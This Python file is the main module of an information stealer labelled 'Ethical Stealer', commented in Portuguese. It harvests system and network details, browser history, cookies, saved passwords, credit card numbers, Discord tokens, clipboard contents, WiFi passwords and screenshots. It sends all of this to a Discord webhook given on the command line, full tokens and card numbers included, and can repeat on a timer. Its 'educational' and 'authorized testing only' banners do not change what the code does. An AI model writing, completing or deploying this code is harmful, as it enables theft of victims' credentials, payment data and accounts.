"""
Ethical Stealer - Arquivo Principal
Autor: Kazys
"""

import asyncio
import sys
import os
from datetime import datetime
from pathlib import Path
from typing import Optional


sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from config import config
from collectors import (
    collect_system,
    collect_network,
    collect_processes,
    collect_browser,
    collect_software,
    collect_clipboard,
    collect_screenshot,
    collect_wifi,
)
from exfiltration import DiscordWebhook, DiscordEmbed


class EthicalStealer:
    """Agente principal que orquestra a coleta e exfiltração de dados"""
    
    def __init__(self, webhook_url: Optional[str] = None):
        self.webhook_url = webhook_url or config.webhook.url
        self.webhook = DiscordWebhook(
            webhook_url=self.webhook_url,
            username=config.webhook.username,
            avatar_url=config.webhook.avatar_url
        )
        self.temp_dir = Path(config.temp_dir)
        self.temp_dir.mkdir(parents=True, exist_ok=True)
        
        self.collected_data = {}
        self.collection_count = 0
    
    async def collect_all(self) -> dict:
        print("Iniciando coleta de dados...")
        self.collected_data = {
            "timestamp": datetime.now().isoformat(),
            "collection_id": self.collection_count + 1
        }
        
        if config.collection.collect_system:
            print("[+] Coletando informações do sistema...")
            self.collected_data["system"] = collect_system()
        
        if config.collection.collect_network:
            print("[+] Coletando informações de rede...")
            self.collected_data["network"] = collect_network()
        
        if config.collection.collect_processes:
            print("[+] Coletando informações de processos...")
            self.collected_data["processes"] = collect_processes()
        
        if config.collection.collect_browser:
            print("[+] Coletando dados do navegador...")
            self.collected_data["browser"] = collect_browser()
        
        if config.collection.collect_software:
            print("[+] Coletando software instalado...")
            self.collected_data["software"] = collect_software()
        
        if config.collection.collect_clipboard:
            print("[+] Coletando conteúdo da área de transferência...")
            self.collected_data["clipboard"] = collect_clipboard()
        
        if config.collection.collect_wifi:
            print("[+] Coletando redes WiFi...")
            self.collected_data["wifi"] = collect_wifi()
        
        if config.collection.collect_screenshot:
            print("[+] Capturando screenshot...")
            self.collected_data["screenshot"] = collect_screenshot(str(self.temp_dir))
        
        print("[*] Coleta de dados concluída!")
        return self.collected_data
    
    def generate_report(self) -> Path:
        """Gera relatório de texto com dados sensíveis."""
        report_lines = [
            "=" * 60,
            "ETHICAL STEALER - RELATÓRIO DE DADOS SENSÍVEIS",
            "=" * 60,
            f"Gerado em: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
            f"ID da Coleta: {self.collected_data.get('collection_id', 'N/A')}",
            "",
        ]
        
        # Adicionar dados sensíveis do navegador
        if self.collected_data.get("browser"):
            browser_collector = self.collected_data["browser"]
            if hasattr(browser_collector, 'to_sensitive_text'):
                report_lines.append(browser_collector.to_sensitive_text())
        
        # Adicionar WiFi (contém senhas)
        if self.collected_data.get("wifi"):
            wifi_collector = self.collected_data["wifi"]
            if hasattr(wifi_collector, 'to_text'):
                report_lines.append(wifi_collector.to_text())
        
        # Adicionar clipboard (pode conter dados sensíveis)
        if self.collected_data.get("clipboard"):
            clip_collector = self.collected_data["clipboard"]
            if clip_collector.data.get('content'):
                report_lines.extend([
                    "",
                    "=" * 40,
                    "📋 CLIPBOARD",
                    "=" * 40,
                    clip_collector.data['content'][:2000],
                    ""
                ])
        
        report_lines.extend([
            "",
            "=" * 60,
            "FIM DO RELATÓRIO",
            "=" * 60,
        ])
        
        timestamp = datetime.now().strftime('%Y%m%d_%H%M%S')
        report_path = self.temp_dir / f"sensitive_report_{timestamp}.txt"
        
        with open(report_path, 'w', encoding='utf-8') as f:
            f.write('\n'.join(report_lines))
        
        return report_path
    
    async def send_to_discord(self):
        """Envia todos os dados coletados para o webhook do Discord."""
        print("[*] Enviando dados para o Discord...")
        
        init_embed = DiscordEmbed("🎯 Nova Coleta Iniciada", "success")
        init_embed.set_description(f"ID da Coleta: `{self.collected_data.get('collection_id', 'N/A')}`")
        init_embed.add_field("⏰ Horário", f"`{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}`", inline=True)
        
        if self.collected_data.get("system"):
            sys_data = self.collected_data["system"].data
            init_embed.add_field("💻 Alvo", f"`{sys_data['machine']['hostname']}`", inline=True)
            init_embed.add_field("👤 Usuário", f"`{sys_data['user']['username']}`", inline=True)
        
        await self.webhook.send_embed(init_embed)
        await asyncio.sleep(1)
        
        if self.collected_data.get("system"):
            print("[+] Enviando informações do sistema...")
            sys_collector = self.collected_data["system"]
            sys_data = sys_collector.data
            
            embed = DiscordEmbed("🖥️ Informações do Sistema", "system")
            embed.add_field("SO", f"`{sys_data['os']['system']} {sys_data['os']['release']}`", inline=True)
            embed.add_field("Arquitetura", f"`{sys_data['os']['architecture']}`", inline=True)
            embed.add_field("Hostname", f"`{sys_data['machine']['hostname']}`", inline=True)
            embed.add_field("Usuário", f"`{sys_data['user']['username']}`", inline=True)
            embed.add_field("Endereço MAC", f"`{sys_data['machine']['mac_address']}`", inline=True)
            embed.add_field("ID da Máquina", f"`{sys_data['machine']['machine_id'][:20]}...`", inline=True)
            
            hw = sys_data['hardware']
            embed.add_field("CPU", f"`{hw.get('processor', 'N/A')[:50]}`", inline=False)
            embed.add_field("Núcleos", f"`{hw.get('cpu_cores', 'N/A')}`", inline=True)
            embed.add_field("RAM", f"`{hw.get('ram_total', 'N/A')}`", inline=True)
            embed.add_field("Uso de RAM", f"`{hw.get('ram_percent', 'N/A')}`", inline=True)
            
            await self.webhook.send_embed(embed)
            await asyncio.sleep(1)
        
        if self.collected_data.get("network"):
            print("[+] Enviando informações de rede...")
            net_collector = self.collected_data["network"]
            net_data = net_collector.data
            
            embed = DiscordEmbed("🌐 Informações de Rede", "network")
            embed.add_field("IP Local", f"`{net_data['local_ip']}`", inline=True)
            
            if isinstance(net_data['public_ip'], dict):
                pub = net_data['public_ip']
                embed.add_field("IP Público", f"`{pub.get('ip', 'N/A')}`", inline=True)
                embed.add_field("Localização", f"`{pub.get('city', 'N/A')}, {pub.get('country', 'N/A')}`", inline=True)
                embed.add_field("Provedor", f"`{pub.get('isp', 'N/A')[:30]}`", inline=True)
            
            conn_count = len(net_data.get('connections', []))
            embed.add_field("Conexões Ativas", f"`{conn_count}`", inline=True)
            
            await self.webhook.send_embed(embed)
            await asyncio.sleep(1)
        
        if self.collected_data.get("browser"):
            print("[+] Enviando dados do navegador...")
            browser_collector = self.collected_data["browser"]
            browser_data = browser_collector.data
            
            for browser_name, data in browser_data.get("browsers", {}).items():
                embed = DiscordEmbed(f"🌍 Navegador: {browser_name.title()}", "browser")
                embed.add_field("Entradas de Histórico", f"`{len(data.get('history', []))}`", inline=True)
                embed.add_field("Cookies", f"`{len(data.get('cookies', []))}`", inline=True)
                embed.add_field("Senhas Salvas", f"`{len(data.get('passwords', []))}`", inline=True)
                embed.add_field("Cartões Salvos", f"`{len(data.get('credit_cards', []))}`", inline=True)
                
                await self.webhook.send_embed(embed)
                await asyncio.sleep(1)
            
            # Embed de senhas
            if browser_data.get("passwords"):
                print("[+] Enviando senhas encontradas...")
                passwords = browser_data["passwords"][:15]  # Limitar a 15
                
                embed = DiscordEmbed("🔐 Senhas Salvas", "error")
                embed.add_field("Total Encontrado", f"`{len(browser_data['passwords'])}`", inline=False)
                
                pwd_text = ""
                for pwd in passwords[:10]:
                    pwd_text += f"**{pwd['url'][:30]}**\n"
                    pwd_text += f"👤 `{pwd['username']}`\n"
                    pwd_text += f"🔑 `{pwd['password'][:20]}{'...' if len(pwd['password']) > 20 else ''}`\n\n"
                
                if pwd_text:
                    embed.add_field("Credenciais", pwd_text[:1000], inline=False)
                
                await self.webhook.send_embed(embed)
                await asyncio.sleep(1)
            
            # Embed de cartões de crédito
            if browser_data.get("credit_cards"):
                print("[+] Enviando cartões encontrados...")
                
                embed = DiscordEmbed("💳 Cartões de Crédito", "error")
                embed.add_field("Total Encontrado", f"`{len(browser_data['credit_cards'])}`", inline=False)
                
                for card in browser_data["credit_cards"][:5]:
                    embed.add_field(
                        f"Cartão - {card['name'][:20]}",
                        f"Número: `{card['number']}`\nValidade: `{card['expiry']}`",
                        inline=True
                    )
                
                await self.webhook.send_embed(embed)
                await asyncio.sleep(1)
            
            # Embed de tokens Discord (está no nível superior do data)
            discord_tokens = browser_data.get("discord_tokens", [])
            if discord_tokens:
                print("[+] Enviando tokens do Discord...")
                
                embed = DiscordEmbed("🎮 Tokens Discord", "warning")
                embed.add_field("Total Encontrado", f"`{len(discord_tokens)}`", inline=False)
                
                for token_info in discord_tokens[:10]:
                    token = token_info['token']
                    # Mostrar token completo para uso
                    embed.add_field(
                        f"🔑 {token_info['source']} ({token_info['type']})",
                        f"```{token}```",
                        inline=False
                    )
                
                await self.webhook.send_embed(embed)
                await asyncio.sleep(1)
        
        if self.collected_data.get("software"):
            print("[+] Enviando informações de software...")
            sw_collector = self.collected_data["software"]
            
            embed = DiscordEmbed("📦 Software Instalado", "info")
            embed.add_field("Total de Programas", f"`{sw_collector.data['total_count']}`", inline=True)
            
            security = sw_collector.get_security_software()
            if security:
                sec_list = ", ".join([s['name'][:20] for s in security[:5]])
                embed.add_field("🛡️ Software de Segurança", f"`{sec_list}`", inline=False)
            
            sample = sw_collector.data['software'][:10]
            sw_list = "\n".join([f"• {s['name'][:35]}" for s in sample])
            embed.add_field("Amostra", f"```{sw_list}```", inline=False)
            
            await self.webhook.send_embed(embed)
            await asyncio.sleep(1)
        
        if self.collected_data.get("clipboard"):
            print("[+] Enviando informações da área de transferência...")
            clip_collector = self.collected_data["clipboard"]
            clip_data = clip_collector.data
            
            embed = DiscordEmbed("📋 Área de Transferência", "info")
            embed.add_field("Tamanho", f"`{clip_data['length']} caracteres`", inline=True)
            
            if clip_data['content']:
                content = clip_data['content'][:500]
                if len(clip_data['content']) > 500:
                    content += "... [truncado]"
                embed.add_field("Conteúdo", f"```{content}```", inline=False)
                
                sensitive = clip_collector.contains_sensitive()
                if sensitive:
                    indicators = ", ".join(sensitive.keys())
                    embed.add_field("⚠️ Indicadores Sensíveis", f"`{indicators}`", inline=False)
            
            await self.webhook.send_embed(embed)
            await asyncio.sleep(1)
        
        if self.collected_data.get("wifi"):
            print("[+] Enviando informações de WiFi...")
            wifi_collector = self.collected_data["wifi"]
            wifi_data = wifi_collector.data
            
            embed = DiscordEmbed("📶 Redes WiFi Salvas", "success")
            embed.add_field("Total de Redes", f"`{wifi_data['total_count']}`", inline=True)
            
            current = wifi_collector.get_current_network()
            if current['connected']:
                embed.add_field("Conectado Atualmente", f"`{current['ssid']}`", inline=True)
            
            if wifi_data['networks']:
                wifi_list = []
                for net in wifi_data['networks'][:10]:
                    pwd = net['password'] if net['password'] else "Sem senha"
                    if len(pwd) > 20:
                        pwd = pwd[:17] + "..."
                    wifi_list.append(f"**{net['ssid']}**: `{pwd}`")
                
                embed.add_field("Redes", "\n".join(wifi_list), inline=False)
            
            await self.webhook.send_embed(embed)
            await asyncio.sleep(1)
        
        if self.collected_data.get("screenshot"):
            print("[+] Enviando screenshot...")
            ss_collector = self.collected_data["screenshot"]
            
            for screenshot_path in ss_collector.get_screenshot_paths():
                await self.webhook.send_screenshot(Path(screenshot_path))
                await asyncio.sleep(1)
        
        print("[+] Enviando relatório consolidado...")
        report_path = self.generate_report()
        
        summary = f"**Resumo da Coleta**\n"
        summary += f"• Sistema: ✅\n" if self.collected_data.get("system") else ""
        summary += f"• Rede: ✅\n" if self.collected_data.get("network") else ""
        summary += f"• Processos: ✅\n" if self.collected_data.get("processes") else ""
        summary += f"• Navegador: ✅\n" if self.collected_data.get("browser") else ""
        summary += f"• Software: ✅\n" if self.collected_data.get("software") else ""
        summary += f"• Clipboard: ✅\n" if self.collected_data.get("clipboard") else ""
        summary += f"• WiFi: ✅\n" if self.collected_data.get("wifi") else ""
        summary += f"• Screenshot: ✅\n" if self.collected_data.get("screenshot") else ""
        
        await self.webhook.send_consolidated_report(report_path, summary)
        
        print("[*] Todos os dados enviados para o Discord!")
        self.collection_count += 1
    
    async def run_once(self):
        """Executa um único ciclo de coleta."""
        await self.collect_all()
        await self.send_to_discord()
    
    async def run_continuous(self):
        """Executa coleta contínua nos intervalos especificados."""
        print(f"[*] Iniciando coleta contínua (intervalo: {config.collection.interval}s)")
        
        while True:
            try:
                await self.run_once()
                print(f"[*] Aguardando {config.collection.interval} segundos...")
                await asyncio.sleep(config.collection.interval)
            except KeyboardInterrupt:
                print("\n[!] Interrompido pelo usuário")
                break
            except Exception as e:
                print(f"[!] Erro durante a coleta: {e}")
                await asyncio.sleep(60)
    
    async def cleanup(self):
        """Limpa recursos utilizados."""
        await self.webhook.close()
        
        if self.temp_dir.exists():
            for file in self.temp_dir.iterdir():
                try:
                    file.unlink()
                except:
                    pass


async def main():
    """Ponto de entrada principal."""
    import argparse
    
    parser = argparse.ArgumentParser(
        description="Ethical Stealer - Ferramenta Educacional de Segurança",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemplos:
  python main.py --webhook SUA_URL_WEBHOOK
  python main.py --webhook SUA_URL_WEBHOOK --once
  python main.py --webhook SUA_URL_WEBHOOK --interval 600

Apenas para fins educacionais. Use com responsabilidade.
        """
    )
    
    parser.add_argument(
        "--webhook", "-w",
        help="URL do webhook do Discord",
        required=True
    )
    parser.add_argument(
        "--once", "-o",
        action="store_true",
        help="Executar uma vez e sair (padrão: contínuo)"
    )
    parser.add_argument(
        "--interval", "-i",
        type=int,
        default=300,
        help="Intervalo de coleta em segundos (padrão: 300)"
    )
    parser.add_argument(
        "--debug", "-d",
        action="store_true",
        help="Ativar modo de depuração"
    )
    
    args = parser.parse_args()
    
    config.webhook.url = args.webhook
    config.collection.interval = args.interval
    config.debug = args.debug
    
    print("""
    ╔═══════════════════════════════════════════════════════════╗
    ║              ETHICAL STEALER v1.0.0                       ║
    ║       Ferramenta Educacional de Pesquisa em Segurança     ║
    ╠═══════════════════════════════════════════════════════════╣
    ║  ⚠️  APENAS PARA TESTES AUTORIZADOS                       ║
    ║  Use apenas em sistemas que você possui ou tem permissão  ║
    ╚═══════════════════════════════════════════════════════════╝
    """)
    
    agent = EthicalStealer(webhook_url=args.webhook)
    
    try:
        if args.once:
            await agent.run_once()
        else:
            await agent.run_continuous()
    finally:
        await agent.cleanup()


if __name__ == "__main__":
    asyncio.run(main())
